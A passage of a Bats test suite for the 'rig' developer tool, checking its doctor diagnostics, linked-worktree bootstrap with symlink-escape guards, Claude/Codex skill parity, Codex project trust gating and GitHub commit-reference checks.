  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="worktree_bootstrap"); assert c["ok"] and c["detail"]=="complete"'
  run bash -c "cd '$linked' && '$linked/bin/rig' sprint audit --all --json"
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); assert d["ok"] and d["command"]=="audit"'

  rm "$linked/bin/rig-sprint"
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor --json"
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="worktree_bootstrap"); assert not c["ok"] and "bin/rig-sprint" in c["detail"]'
  run bash -c "cd '$linked' && '$linked/bin/rig' worktree bootstrap"
  [ "$status" -eq 0 ]
  [ -x "$linked/bin/rig-sprint" ]

  rm "$linked/.gitleaks.toml"
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor --json"
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="worktree_bootstrap"); assert c["state"]=="fail" and ".gitleaks.toml" in c["detail"]'
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor fix --check worktree_bootstrap --json"
  [ "$status" -eq 0 ]
  [ ! -e "$linked/.gitleaks.toml" ]
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor fix --check worktree_bootstrap --confirm --json"
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); assert d["status"]=="applied"'
  [ -f "$linked/.gitleaks.toml" ]

  rm "$linked/bin/rig-snapshot.py"
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor --json"
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="worktree_bootstrap"); assert not c["ok"] and "bin/rig-snapshot.py" in c["detail"]'
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor fix --check worktree_bootstrap --confirm --json"
  [ "$status" -eq 0 ]
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor --json"
  [ "$status" -eq 0 ]

  rm "$linked/bin/rig-snapshot.py"
  ln -s "$BATS_TEST_TMPDIR/outside-snapshot" "$linked/bin/rig-snapshot.py"
  run bash -c "cd '$linked' && '$linked/bin/rig' worktree bootstrap"
  [ "$status" -ne 0 ]
  [[ "$output" == *"bin/rig-snapshot.py"* && "$output" == *"symlink"* ]] || return 1
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor fix --check worktree_bootstrap --confirm --json"
  [ "$status" -eq 1 ]
  [ -L "$linked/bin/rig-snapshot.py" ]
  [ ! -e "$BATS_TEST_TMPDIR/outside-snapshot" ]

  rm -rf "$linked/bin"
  mkdir -p "$BATS_TEST_TMPDIR/outside-bin"
  ln -s "$BATS_TEST_TMPDIR/outside-bin" "$linked/bin"
  run bash -c "cd '$linked' && '$CASE_DIR/bin/rig' worktree bootstrap"
  [ "$status" -ne 0 ]
  [[ "$output" == *"symlink"* ]] || return 1
  run bash -c "cd '$linked' && '$CASE_DIR/bin/rig' doctor fix --check worktree_bootstrap --confirm --json"
  [ "$status" -eq 1 ]
  [ ! -e "$BATS_TEST_TMPDIR/outside-bin/rig" ]
}

@test "linked stealth worktree bootstrap restores missing Husky hook wiring" {
  local external="$BATS_TEST_TMPDIR/external-rig"
  local linked="$BATS_TEST_TMPDIR/linked"
  mkdir -p "$external/memory" "$CASE_DIR/.husky/_"
  cp "$CASE_DIR/.rig/memory/.rig-manifest" "$external/memory/.rig-manifest"
  printf '%s\n' "$external" > "$CASE_DIR/.rigpath"
  printf '.husky/\n.rigpath\nCLAUDE.md\nPROJECT_BRIEF.md\n.claude/\n' > "$CASE_DIR/.git/info/exclude"
  printf '#!/bin/sh\nexit 0\n' > "$CASE_DIR/.husky/commit-msg"
  printf '#!/bin/sh\nexit 0\n' > "$CASE_DIR/.husky/_/commit-msg"
  chmod +x "$CASE_DIR/.husky/commit-msg" "$CASE_DIR/.husky/_/commit-msg"
  printf 'seed\n' > "$CASE_DIR/README.md"
  git -C "$CASE_DIR" config user.email test@example.com
  git -C "$CASE_DIR" config user.name Test
  git -C "$CASE_DIR" add README.md
  git -C "$CASE_DIR" commit -qm seed
  git -C "$CASE_DIR" worktree add -q -b linked-hooks "$linked"
  mkdir -p "$linked/.husky"
  printf 'linked hook\n' > "$linked/.husky/commit-msg"

  run bash -c "cd '$linked' && '$CASE_DIR/bin/rig' worktree bootstrap"
  [ "$status" -eq 0 ] || { echo "$output" >&3; return 1; }
  [ -f "$linked/.husky/_/commit-msg" ]
  grep -q 'linked hook' "$linked/.husky/commit-msg"
}

@test "linked Codex-only worktree requires present primary artifacts but not absent Claude assets" {
  local external="$BATS_TEST_TMPDIR/external-rig"
  local linked="$BATS_TEST_TMPDIR/linked"
  rm -rf "$CASE_DIR/.claude"
  mkdir -p "$external/memory" "$CASE_DIR/.codex" "$CASE_DIR/.agents/skills"
  local launcher
  for launcher in "$CASE_DIR"/bin/*; do
    printf 'hash bin/%s\n' "${launcher##*/}" >> "$external/memory/.rig-manifest"
  done
  printf '%s\n' "$external" > "$CASE_DIR/.rigpath"
  printf '{"hooks":{}}\n' > "$CASE_DIR/.codex/hooks.json"
  printf 'CLAUDE.md\nPROJECT_BRIEF.md\n.claude/\n.codex/\n.agents/\n.rigpath\n' > "$CASE_DIR/.git/info/exclude"
  printf 'seed\n' > "$CASE_DIR/README.md"
  git -C "$CASE_DIR" config user.email test@example.com
  git -C "$CASE_DIR" config user.name Test
  git -C "$CASE_DIR" add README.md
  git -C "$CASE_DIR" commit -qm seed
  git -C "$CASE_DIR" worktree add -q -b linked-test "$linked"

  run bash -c "cd '$linked' && '$CASE_DIR/bin/rig' worktree bootstrap"
  [ "$status" -eq 0 ]
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor --json"
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="worktree_bootstrap"); assert c["state"]=="pass" and ".claude" not in c["detail"]'

  rm -rf "$linked/.codex"
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor --json"
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="worktree_bootstrap"); assert c["state"]=="fail" and ".codex" in c["detail"]'
}

@test "linked stealth worktree bootstrap restores session queries through an external .rigpath" {
  local external="$BATS_TEST_TMPDIR/external-rig"
  local linked="$BATS_TEST_TMPDIR/linked"
  local session_file="$external/memory/sessions/session-linked.json"
  export EXPECTED_SESSION_FILE="$session_file"
  mkdir -p "$external/memory/sessions"
  cp "$CASE_DIR/.rig/memory/.rig-manifest" "$external/memory/.rig-manifest"
  printf '%s\n' "$external" > "$CASE_DIR/.rigpath"
  printf 'CLAUDE.md\nPROJECT_BRIEF.md\n.claude/\n.rigpath\nbin/rig\n' > "$CASE_DIR/.git/info/exclude"
  printf '%s\n' '{"anchor":"linked-session","status":"active","branch":"feat/linked"}' > "$session_file"
  printf 'seed\n' > "$CASE_DIR/README.md"
  git -C "$CASE_DIR" config user.email test@example.com
  git -C "$CASE_DIR" config user.name Test
  git -C "$CASE_DIR" add README.md
  git -C "$CASE_DIR" commit -qm seed
  git -C "$CASE_DIR" worktree add -q -b linked-test "$linked"

  run bash -c "cd '$linked' && '$CASE_DIR/bin/rig' worktree bootstrap"
  [ "$status" -eq 0 ]
  [ -f "$linked/bin/rig-session-resolve.py" ]
  run env RIG_SESSION_FILE="$session_file" "$linked/bin/rig" session resolve --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); assert d["ok"] and d["anchor"]=="linked-session" and d["session_file"]==os.path.realpath(os.environ["EXPECTED_SESSION_FILE"])'

  rm "$linked/bin/rig-session-resolve.py"
  run bash -c "cd '$linked' && '$linked/bin/rig' doctor --json"
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="worktree_bootstrap"); assert not c["ok"] and "bin/rig-session-resolve.py" in c["detail"] and "worktree bootstrap" in c["detail"]'

  run bash -c "cd '$linked' && '$CASE_DIR/bin/rig' worktree bootstrap"
  [ "$status" -eq 0 ]
  run env RIG_SESSION_FILE="$session_file" "$linked/bin/rig" session resolve --json
  [ "$status" -eq 0 ]
  [[ "$output" == *'"anchor": "linked-session"'* ]] || return 1
}

@test "worktree bootstrap: never copies .claude/worktrees/ into a linked worktree (self-recursion guard)" {
  printf '%s\n' "$BATS_TEST_TMPDIR/external-rig" > "$CASE_DIR/.rigpath"
  printf 'secret config\n' > "$CASE_DIR/.gitleaks.toml"
  printf 'seed\n' > "$CASE_DIR/README.md"
  git -C "$CASE_DIR" config user.email test@example.com
  git -C "$CASE_DIR" config user.name Test
  git -C "$CASE_DIR" add README.md
  git -C "$CASE_DIR" commit -qm seed

  # A linked worktree living inside the primary's own .claude/worktrees/ is
  # this repo's real convention. Seed a sibling worktree dir there too --
  # both conditions together (worktree nested under .claude/, siblings
  # already present) are what made shutil.copytree walk into its own output
  # mid-copy and recurse with no base case (found live: ~110MB / 30+ nested
  # directory levels from a single bootstrap call).
  mkdir -p "$CASE_DIR/.claude/worktrees/sibling/.claude"
  git -C "$CASE_DIR" worktree add -q -b child-branch "$CASE_DIR/.claude/worktrees/child"

  run bash -c "cd '$CASE_DIR/.claude/worktrees/child' && '$CASE_DIR/bin/rig' worktree bootstrap"
  [ "$status" -eq 0 ]

  # The fix: never copy "worktrees" at all -- neither the sibling nor a
  # self-referential copy of the child's own destination.
  [ ! -e "$CASE_DIR/.claude/worktrees/child/.claude/worktrees" ]

  # Everything else the bootstrap is actually meant to restore still arrives.
  [ -f "$CASE_DIR/.claude/worktrees/child/.gitleaks.toml" ]
  [ -f "$CASE_DIR/.claude/worktrees/child/.rigpath" ]
  [ -x "$CASE_DIR/.claude/worktrees/child/bin/rig" ]
  [ -f "$CASE_DIR/.claude/worktrees/child/.claude/settings.json" ]
  [ -f "$CASE_DIR/.claude/worktrees/child/.claude/commands/rig-task.md" ]
}

@test "Codex skill ambiguity is reported without guessing" {
  mkdir -p "$CASE_DIR/.agents/skills/task" "$CASE_DIR/.agents/skills/unrelated"
  make_generated_skill rig-task
  printf '%s\n' '---' > "$CASE_DIR/.agents/skills/unrelated/SKILL.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_skill_parity"); assert "ship" in c["detail"] and "unrelated" in c["detail"]'
}

@test "Codex skill parity compares generated content with provider invocation and base-branch transforms" {
  printf 'base-branch: main\nissue-tracking: none\n' > "$CASE_DIR/CLAUDE.md"
  printf '# /rig-task on [BASE_BRANCH]; use /rig-self-feedback; keep /not-a-rig-command\nissue-tracking: none\n' > "$CASE_DIR/.claude/commands/rig-task.md"
  printf '# /rig-ship on [BASE_BRANCH]\nissue-tracking: none\n' > "$CASE_DIR/.claude/commands/rig-ship.md"
  make_generated_skill rig-task
  make_generated_skill rig-ship
  printf '# $rig-task on main; use $rig-self-feedback; keep /not-a-rig-command\nissue-tracking: none\n' > "$CASE_DIR/.agents/skills/rig-task/references/command.md"
  printf '# $rig-ship on main\nissue-tracking: none\n' > "$CASE_DIR/.agents/skills/rig-ship/references/command.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_skill_parity"); assert c["state"]=="pass"'

  printf '# $rig-task on main; use $rig-self-feedback; keep $not-a-rig-command\nissue-tracking: none\n' > "$CASE_DIR/.agents/skills/rig-task/references/command.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_skill_parity"); assert c["state"]=="fail" and "task" in c["detail"]'
  printf '# $rig-task on main; use $rig-self-feedback; keep /not-a-rig-command\nissue-tracking: none\n' > "$CASE_DIR/.agents/skills/rig-task/references/command.md"

  printf '\nPARITY-DRIFT-CANARY\n' >> "$CASE_DIR/.claude/commands/rig-ship.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_skill_parity"); assert c["state"]=="fail" and "ship" in c["detail"]'

  printf '# /rig-ship on [BASE_BRANCH]\nissue-tracking: none\n' > "$CASE_DIR/.claude/commands/rig-ship.md"
  printf '\nPARITY-DRIFT-CANARY\n' >> "$CASE_DIR/.agents/skills/rig-ship/SKILL.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_skill_parity"); assert c["state"]=="fail" and "ship" in c["detail"] and "wrapper" in c["detail"]'
}

@test "Codex parity accepts a copied Claude skill as an intentional extra" {
  make_generated_skill rig-task
  make_generated_skill rig-ship
  mkdir -p "$CASE_DIR/.claude/skills/custom" "$CASE_DIR/.agents/skills/custom" \
    "$CASE_DIR/.claude/skills/assets" "$CASE_DIR/.agents/skills/assets"
  printf '%s\n' '---' 'name: custom' '---' > "$CASE_DIR/.claude/skills/custom/SKILL.md"
  cp "$CASE_DIR/.claude/skills/custom/SKILL.md" "$CASE_DIR/.agents/skills/custom/SKILL.md"
  printf 'copied resource\n' > "$CASE_DIR/.claude/skills/assets/notes.txt"
  cp "$CASE_DIR/.claude/skills/assets/notes.txt" "$CASE_DIR/.agents/skills/assets/notes.txt"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_skill_parity"); assert c["state"]=="pass" and "copied" in c["detail"]'

  printf '\nPARITY-DRIFT-CANARY\n' >> "$CASE_DIR/.agents/skills/custom/SKILL.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_skill_parity"); assert c["state"]=="fail" and "copied skill drift: custom" in c["detail"]'
}

@test "copied Claude skill names are not allowed slash-command rewrites" {
  make_generated_skill rig-task
  make_generated_skill rig-ship
  mkdir -p "$CASE_DIR/.claude/skills/foo" "$CASE_DIR/.agents/skills/foo"
  printf 'copied skill\n' > "$CASE_DIR/.claude/skills/foo/SKILL.md"
  cp "$CASE_DIR/.claude/skills/foo/SKILL.md" "$CASE_DIR/.agents/skills/foo/SKILL.md"
  printf 'Use /foo\n' >> "$CASE_DIR/.claude/commands/rig-task.md"
  printf 'Use $foo\n' >> "$CASE_DIR/.agents/skills/rig-task/references/command.md"

  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["codex_skill_parity"]["state"]=="fail" and "task" in c["codex_skill_parity"]["detail"]'
}

@test "Codex parity is advisory when a generator base branch is unknowable" {
  printf '/rig-task on [BASE_BRANCH]\nissue-tracking: none\n' > "$CASE_DIR/.claude/commands/rig-task.md"
  make_generated_skill rig-task
  make_generated_skill rig-ship
  printf '$rig-task on main\nissue-tracking: none\n' > "$CASE_DIR/.agents/skills/rig-task/references/command.md"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_skill_parity"); assert c["state"]=="advisory" and "base-branch" in c["detail"]'
}

@test "stealth doctor detects divergent generated reference without changing either file" {
  local external="$BATS_TEST_TMPDIR/external-rig"
  mkdir -p "$external/memory"
  cp "$CASE_DIR/.rig/memory/.rig-manifest" "$external/memory/.rig-manifest"
  printf '%s\n' "$external" > "$CASE_DIR/.rigpath"
  printf 'CLAUDE.md\nPROJECT_BRIEF.md\n.claude/\n.agents/\n.rigpath\n' > "$CASE_DIR/.git/info/exclude"
  make_generated_skill rig-task
  make_generated_skill rig-ship
  printf '\nPARITY-DRIFT-CANARY\n' >> "$CASE_DIR/.agents/skills/rig-ship/references/command.md"
  local before_source before_reference
  before_source="$(cksum "$CASE_DIR/.claude/commands/rig-ship.md")"
  before_reference="$(cksum "$CASE_DIR/.agents/skills/rig-ship/references/command.md")"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_skill_parity"); assert c["state"]=="fail" and "ship" in c["detail"]'
  [ "$before_source" = "$(cksum "$CASE_DIR/.claude/commands/rig-ship.md")" ]
  [ "$before_reference" = "$(cksum "$CASE_DIR/.agents/skills/rig-ship/references/command.md")" ]
}

@test "Codex target requires trust before a fallback-delivered brain counts" {
  printf '{"schema_version":1,"agents":["codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  mkdir -p "$CASE_DIR/.codex"
  printf 'project_doc_fallback_filenames = ["OTHER.md"]\n' > "$CASE_DIR/.codex/config.toml"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_project_instructions"); assert not c["ok"] and "no effective" in c["detail"]'

  # The fallback names CLAUDE.md and the file exists, but the project has no
  # trust entry, so Codex loads no project config and therefore no brain (#905).
  printf 'project_doc_fallback_filenames = ["OTHER.md", "CLAUDE.md"]\n' > "$CASE_DIR/.codex/config.toml"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["name"] == "codex_project_instructions")
assert item["state"] == "fail", item
assert "gated by project trust" in item["detail"], item
assert "trust_level=not recorded" in item["detail"], item
assert "[projects." in item["fix"] and "trust_level = \"trusted\"" in item["fix"], item
'

  trust_codex_project
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_project_instructions"); assert c["ok"] and "CLAUDE.md" in c["detail"] and "trust_level=trusted" in c["detail"]'
}

@test "an explicitly untrusted Codex project gates an AGENTS.md brain" {
  # Codex probes confirm explicit distrust blocks AGENTS.md as well as the
  # project config, so this must not pass while the chain says nothing loads.
  printf '{"schema_version":1,"agents":["codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  printf 'native guidance\n' > "$CASE_DIR/AGENTS.md"
  untrust_codex_project
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
checks = {c["name"]: c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"]}
instructions = checks["codex_project_instructions"]
assert instructions["state"] == "advisory", instructions
assert "gated by project trust" in instructions["detail"], instructions
assert "trust_level=untrusted" in instructions["detail"], instructions
assert "[projects." in instructions["fix"], instructions
chain = checks["codex_instruction_chain"]
assert chain["state"] != "pass", chain
assert "gated by project trust" in chain["detail"], chain
'
  # The same project with trust recorded passes through the AGENTS.md path.
  rm -f "$HOME/.codex/config.toml"
  trust_codex_project
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; c=next(x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"] if x["name"]=="codex_project_instructions"); assert c["state"]=="pass" and c["detail"]=="AGENTS.md takes precedence", c'
}

@test "an explicitly untrusted Codex project is advisory and never pass" {
  printf '{"schema_version":1,"agents":["codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  mkdir -p "$CASE_DIR/.codex"
  printf 'project_doc_fallback_filenames = ["CLAUDE.md"]\n' > "$CASE_DIR/.codex/config.toml"
  untrust_codex_project
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert '
import json, os
item = next(c for c in json.loads(os.environ["JSON_OUTPUT"])["checks"] if c["name"] == "codex_project_instructions")
assert item["state"] == "advisory", item
assert "gated by project trust" in item["detail"], item
assert "trust_level=untrusted" in item["detail"], item
assert "[projects." in item["fix"], item
'
}

@test "Codex runtime doctor skips Codex runtime gates when project target is Claude-only" {
  run env CODEX_THREAD_ID=doctor-thread "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["codex_project_target_runtime"]["ok"] and "not an installed project target" in c["codex_project_target_runtime"]["detail"]; assert c["codex_session_runtime"]["ok"] and "not required" in c["codex_session_runtime"]["detail"]'
}

@test "Codex-selected runtime doctor reports missing project target infrastructure and retrofit command" {
  printf '{"schema_version":1,"agents":["claude","codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  run env CODEX_THREAD_ID=doctor-thread "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert not c["codex_project_target_runtime"]["ok"] and ".codex/hooks.json" in c["codex_project_target_runtime"]["detail"] and "--project-agent both" in c["codex_project_target_runtime"]["detail"]; assert not c["codex_session_runtime"]["ok"] and "session retrofit" in c["codex_session_runtime"]["detail"]'
}

@test "Codex runtime doctor reports malformed nested v1 records as JSON" {
  printf '{"schema_version":1,"agents":["claude","codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  mkdir -p "$CASE_DIR/.rig/memory/sessions"
  printf '{"schema_version":1,"agent":"codex","native":"bad type","project":{"identity":"any"},"lifecycle":{"state":"active"}}\n' \
    > "$CASE_DIR/.rig/memory/sessions/session-malformed.json"
  run env CODEX_THREAD_ID=old-thread "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_session_runtime"); assert not c["ok"] and "session-malformed.json" in c["detail"] and "malformed" in c["detail"]'
  printf '{"schema_version":1,"agent":"codex","native":{"session_id":["bad"]},"project":{"identity":"any"},"lifecycle":{"state":"active"}}\n' \
    > "$CASE_DIR/.rig/memory/sessions/session-malformed.json"
  run env CODEX_THREAD_ID=old-thread "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_session_runtime"); assert not c["ok"] and "session-malformed.json" in c["detail"] and "malformed" in c["detail"]'
}

@test "Codex runtime doctor passes after target infrastructure and current-thread binding exist" {
  printf '{"schema_version":1,"agents":["claude","codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  mkdir -p "$CASE_DIR/.codex/hooks" "$CASE_DIR/.agents/skills/task" "$CASE_DIR/.agents/skills/rig-ship"
  printf '{"hooks":{}}\n' > "$CASE_DIR/.codex/hooks.json"
  printf 'project_doc_fallback_filenames = ["CLAUDE.md"]\n' > "$CASE_DIR/.codex/config.toml"
  trust_codex_project
  printf '#!/usr/bin/env bash\n' > "$CASE_DIR/.codex/hooks/rig-adapter.sh"
  chmod +x "$CASE_DIR/.codex/hooks/rig-adapter.sh"
  make_generated_skill rig-task
  make_generated_skill rig-ship

  run env CODEX_THREAD_ID=doctor-thread "$CASE_DIR/bin/rig" session retrofit --agent codex --from-env --source resume --json
  [ "$status" -eq 0 ]
  run env CODEX_THREAD_ID=doctor-thread "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["codex_project_target_runtime"]["ok"] and c["codex_session_runtime"]["ok"]'
}

@test "native AGENTS files take precedence for Codex without being modified" {
  printf '{"schema_version":1,"agents":["codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  printf 'native guidance\n' > "$CASE_DIR/AGENTS.override.md"
  before="$(cksum "$CASE_DIR/AGENTS.override.md")"
  run "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_project_instructions"); assert c["ok"] and "AGENTS.override.md takes precedence" == c["detail"]'
  [ "$before" = "$(cksum "$CASE_DIR/AGENTS.override.md")" ]
}

@test "Python 3.9 doctor rejects fallback nested under a project table" {
  printf '{"schema_version":1,"agents":["codex"]}\n' > "$CASE_DIR/.rig/install-targets.json"
  mkdir -p "$CASE_DIR/.codex"
  cat > "$CASE_DIR/.codex/config.toml" <<'EOF'
[projects."/tmp/example"]
trust_level = "trusted"
project_doc_fallback_filenames = ["CLAUDE.md"]
EOF
  run env _RIG_TEST_NO_TOMLLIB=1 "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c=next(x for x in d["checks"] if x["name"]=="codex_project_instructions"); assert not c["ok"] and "top-level" in c["detail"]'
}

@test "GitHub tracker uses safely stubbed auth and detects commit drift" {
  printf 'issue-tracking: github\n' > "$CASE_DIR/CLAUDE.md"
  cat > "$FAKE_BIN/gh" <<'SH'
#!/usr/bin/env bash
if [[ "$1 $2" == "auth status" ]]; then exit "${FAKE_GH_STATUS:-0}"; fi
if [[ "$1 $2" == "pr list" ]]; then printf '%s\n' '[{"title":"feat: healthy","body":"Closes #12"}]'; exit 0; fi
exit 99
SH
  chmod +x "$FAKE_BIN/gh"
  git -C "$CASE_DIR" config user.email test@example.com
  git -C "$CASE_DIR" config user.name Test
  git -C "$CASE_DIR" remote add origin git@github.com:example/project.git
  git -C "$CASE_DIR" add . && git -C "$CASE_DIR" commit -qm 'feat: healthy [#12]'
  run env PATH="$FAKE_BIN:$PATH" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); c={x["name"]:x for x in d["checks"]}; assert c["github_auth"]["ok"] and c["recent_commit_references"]["ok"] and c["recent_pr_references"]["ok"]'

  local base_branch
  base_branch="$(git -C "$CASE_DIR" branch --show-current)"
  git -C "$CASE_DIR" checkout -qb feature
  printf 'side\n' > "$CASE_DIR/side"
  git -C "$CASE_DIR" add side
  git -C "$CASE_DIR" commit -qm 'feat: side [#12]'
  git -C "$CASE_DIR" checkout -q "$base_branch"
  git -C "$CASE_DIR" merge --no-ff -qm 'Merge pull request #42 from example/feature' feature
  [ "$(git -C "$CASE_DIR" rev-list --parents -n 1 HEAD | wc -w | tr -d ' ')" -eq 3 ]
  run env PATH="$FAKE_BIN:$PATH" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["recent_commit_references"]["state"]=="pass" and "merge" in c["recent_commit_references"]["detail"]'

  printf x > "$CASE_DIR/drift" && git -C "$CASE_DIR" add drift && git -C "$CASE_DIR" commit -qm 'feat: missing reference'
  run env PATH="$FAKE_BIN:$PATH" "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; d=json.loads(os.environ["JSON_OUTPUT"]); assert not next(x for x in d["checks"] if x["name"]=="recent_commit_references")["ok"]'
}

@test "doctor honours the # no-issue bypass for a release commit and a release PR (#931)" {
  init_github_case
  git -C "$CASE_DIR" commit -qm 'chore(release): v9.9.9' -m '# no-issue'

  run env PATH="$FAKE_BIN:$PATH" \
    FAKE_PR_PAYLOAD='[{"title":"chore(release): v9.9.9","body":"Release PR.\r\n\r\n# no-issue\r\n"}]' \
    "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 0 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["recent_commit_references"]["state"]=="pass", c["recent_commit_references"]; assert c["recent_pr_references"]["state"]=="pass", c["recent_pr_references"]'
}

@test "doctor still fails an ordinary unlinked commit beside a bypassed release commit (#931)" {
  init_github_case
  git -C "$CASE_DIR" commit -qm 'chore(release): v9.9.9' -m '# no-issue'
  printf 'drift\n' > "$CASE_DIR/drift"
  git -C "$CASE_DIR" add drift
  git -C "$CASE_DIR" commit -qm 'feat: unlinked work'

  run env PATH="$FAKE_BIN:$PATH" \
    FAKE_PR_PAYLOAD='[{"title":"chore(release): v9.9.9","body":"# no-issue"}]' \
    "$CASE_DIR/bin/rig" doctor --json
  [ "$status" -eq 1 ]
  json_assert 'import json,os; c={x["name"]:x for x in json.loads(os.environ["JSON_OUTPUT"])["checks"]}; assert c["recent_commit_references"]["state"]=="fail", c["recent_commit_references"]; assert "first drift: feat: unlinked work" in c["recent_commit_references"]["detail"], c["recent_commit_references"]; assert c["recent_pr_references"]["state"]=="pass", c["recent_pr_references"]'
}

@test "doctor does not exempt a chore(release) subject without the marker (#931)" {
  init_github_case
